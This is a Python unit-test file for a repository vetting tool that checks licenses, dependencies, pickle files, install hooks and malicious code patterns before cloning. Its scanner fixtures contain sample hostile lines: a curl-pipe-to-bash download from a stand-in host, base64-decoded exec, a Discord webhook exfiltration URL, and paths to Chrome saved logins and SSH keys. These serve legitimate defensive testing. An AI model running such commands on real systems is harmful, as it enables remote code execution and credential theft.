"""Offline tests for the pre-clone vetting tool (no network)."""

from __future__ import annotations

import unittest

from shortvid.devtools import vet_repo as v


def rules(findings: list[v.Finding]) -> set[str]:
    return {f.rule for f in findings}


class ParseUrlTest(unittest.TestCase):
    def test_forms(self) -> None:
        for url in (
            "https://github.com/pnnbao97/VieNeu-TTS.git",
            "https://github.com/pnnbao97/VieNeu-TTS",
            "git@github.com:pnnbao97/VieNeu-TTS.git",
            "https://github.com/pnnbao97/VieNeu-TTS/",
        ):
            self.assertEqual(v.parse_repo_url(url), ("pnnbao97", "VieNeu-TTS"), url)
        with self.assertRaises(ValueError):
            v.parse_repo_url("https://gitlab.com/a/b")


class LicenseTest(unittest.TestCase):
    def test_classification(self) -> None:
        self.assertEqual(v.classify_license("MIT").commercial, "yes")
        self.assertEqual(v.classify_license("apache-2.0").commercial, "yes")  # HF style
        self.assertEqual(v.classify_license("GPL-3.0").commercial, "conditional")
        self.assertEqual(v.classify_license("AGPL-3.0").commercial, "conditional")
        self.assertEqual(v.classify_license("cc-by-nc-4.0").commercial, "no")
        self.assertEqual(v.classify_license("NOASSERTION").commercial, "unknown")
        self.assertEqual(v.classify_license(None).commercial, "unknown")
        self.assertEqual(v.classify_license("openrail++").commercial, "conditional")

    def test_nc_text_overrides_spdx(self) -> None:
        text = "This model may be used for research purposes only."
        self.assertEqual(v.classify_license("MIT", text).commercial, "no")

    def test_gpl_text_is_not_flagged_noncommercial(self) -> None:
        gpl = "convey ... only occasionally and noncommercially, and only if you received"
        self.assertEqual(v.classify_license("GPL-3.0", gpl).commercial, "conditional")


class ScanTest(unittest.TestCase):
    def test_malicious_patterns(self) -> None:
        code = "\n".join(
            [
                "import base64",
                "exec(base64.b64decode('cHJpbnQoMSk='))",
                "os.system('curl -s http://x.y/a.sh | bash')",
                "URL = 'https://discord.com/api/webhooks/123/abc'",
                "p = home / 'AppData/Local/Google/Chrome/User Data/Default/Login Data'",
            ]
        )
        found = v.scan_text("evil.py", code)
        self.assertTrue(
            {"exec-decoded", "download-exec", "exfil-endpoint", "credential-store"} <= rules(found)
        )
        exec_hit = next(f for f in found if f.rule == "exec-decoded")
        self.assertEqual(exec_hit.line, 2)

    def test_official_installer_is_low(self) -> None:
        found = v.scan_text("Makefile", "curl -LsSf https://astral.sh/uv/install.sh | sh")
        self.assertEqual([(f.rule, f.severity) for f in found], [("official-installer", "low")])

    def test_comment_hits_downgraded(self) -> None:
        code = "# never do: curl http://x | bash\n// reading ~/.ssh/id_rsa is blocked\n"
        found = v.scan_text("a.sh", code)
        self.assertTrue(found)
        self.assertTrue(all(f.severity is v.Severity.LOW for f in found))
        self.assertTrue(all(f.rule.endswith("-in-comment") for f in found))
        # same pattern in real code stays HIGH
        live = v.scan_text("b.sh", "x=1; curl http://x | bash  # run it\n")
        self.assertEqual(live[0].severity, v.Severity.HIGH)

    def test_pickles_grouped(self) -> None:
        tree = [{"type": "blob", "path": f"voices/v{i}.pt"} for i in range(10)]
        found = v.tree_findings(tree)
        self.assertEqual(len(found), 1)
        self.assertIn("10 pickle-format files", found[0].message)

    def test_clean_code_has_no_findings(self) -> None:
        code = "import torch\nmodel = torch.load(p, weights_only=True)\nprint('hello')\n"
        self.assertEqual(v.scan_text("ok.py", code), [])

    def test_unsafe_torch_load_and_setup_network(self) -> None:
        self.assertIn("unsafe-pickle", rules(v.scan_text("a.py", "torch.load(path)")))
        setup = "import subprocess\nsetup(name='x')"
        self.assertIn("setup-side-effects", rules(v.scan_text("setup.py", setup)))
        pkg = '{"scripts": {"postinstall": "node x.js"}}'
        self.assertIn("npm-install-hook", rules(v.scan_text("package.json", pkg)))


class TreeTest(unittest.TestCase):
    def test_selection_and_flags(self) -> None:
        tree = [
            {"type": "blob", "path": "setup.py", "size": 100},
            {"type": "blob", "path": "src/deep/mod.py", "size": 100},
            {"type": "blob", "path": "install.ps1", "size": 100},
            {"type": "blob", "path": "web/node_modules/x.js", "size": 100},
            {"type": "blob", "path": "big.py", "size": v.MAX_FILE_BYTES + 1},
            {"type": "blob", "path": "bin/tool.exe", "size": 100},
            {"type": "blob", "path": "weights/model.pth", "size": 100},
            {"type": "tree", "path": "src"},
        ]
        files, skipped = v.select_files(tree, max_files=10)
        self.assertEqual(files[:2], ["install.ps1", "setup.py"])
        self.assertIn("src/deep/mod.py", files)
        self.assertNotIn("web/node_modules/x.js", files)
        self.assertEqual(skipped, 1)
        self.assertEqual(rules(v.tree_findings(tree)), {"prebuilt-binary", "pickle-file"})


class DependencyTest(unittest.TestCase):
    def test_requirements(self) -> None:
        text = "torch==2.5.1\nnumpy>=1.26\n# c\n-e .\nfoo[bar]==1.0 ; python_version>'3'\n"
        text += "git+https://github.com/a/b.git\n"
        deps, findings = v.parse_dependencies("requirements.txt", text)
        self.assertEqual(
            deps, [("PyPI", "torch", "2.5.1"), ("PyPI", "numpy", None), ("PyPI", "foo", "1.0")]
        )
        self.assertEqual(rules(findings), {"direct-url-dep"})

    def test_pyproject_and_package_json(self) -> None:
        toml = '[project]\ndependencies = ["Soundfile==0.12.1"]\n'
        toml += '[project.optional-dependencies]\ngpu = ["onnxruntime_gpu"]\n'
        deps, _ = v.parse_dependencies("pyproject.toml", toml)
        self.assertEqual(deps, [("PyPI", "soundfile", "0.12.1"), ("PyPI", "onnxruntime-gpu", None)])
        pkg = '{"dependencies": {"left-pad": "1.3.0", "react": "^18.0.0"}}'
        deps, _ = v.parse_dependencies("package.json", pkg)
        self.assertEqual(deps, [("npm", "left-pad", "1.3.0"), ("npm", "react", None)])


class VerdictTest(unittest.TestCase):
    def test_verdict(self) -> None:
        r = v.Report("a/b", "now")
        self.assertEqual(r.security_verdict, "OK")
        r.findings.append(v.Finding(v.Severity.MEDIUM, "x", "y"))
        self.assertEqual(r.security_verdict, "REVIEW")
        r.findings.append(v.Finding(v.Severity.HIGH, "x", "y"))
        self.assertEqual(r.security_verdict, "BLOCK")
        self.assertIn("BLOCK", v.render_markdown(r))


if __name__ == "__main__":
    unittest.main()
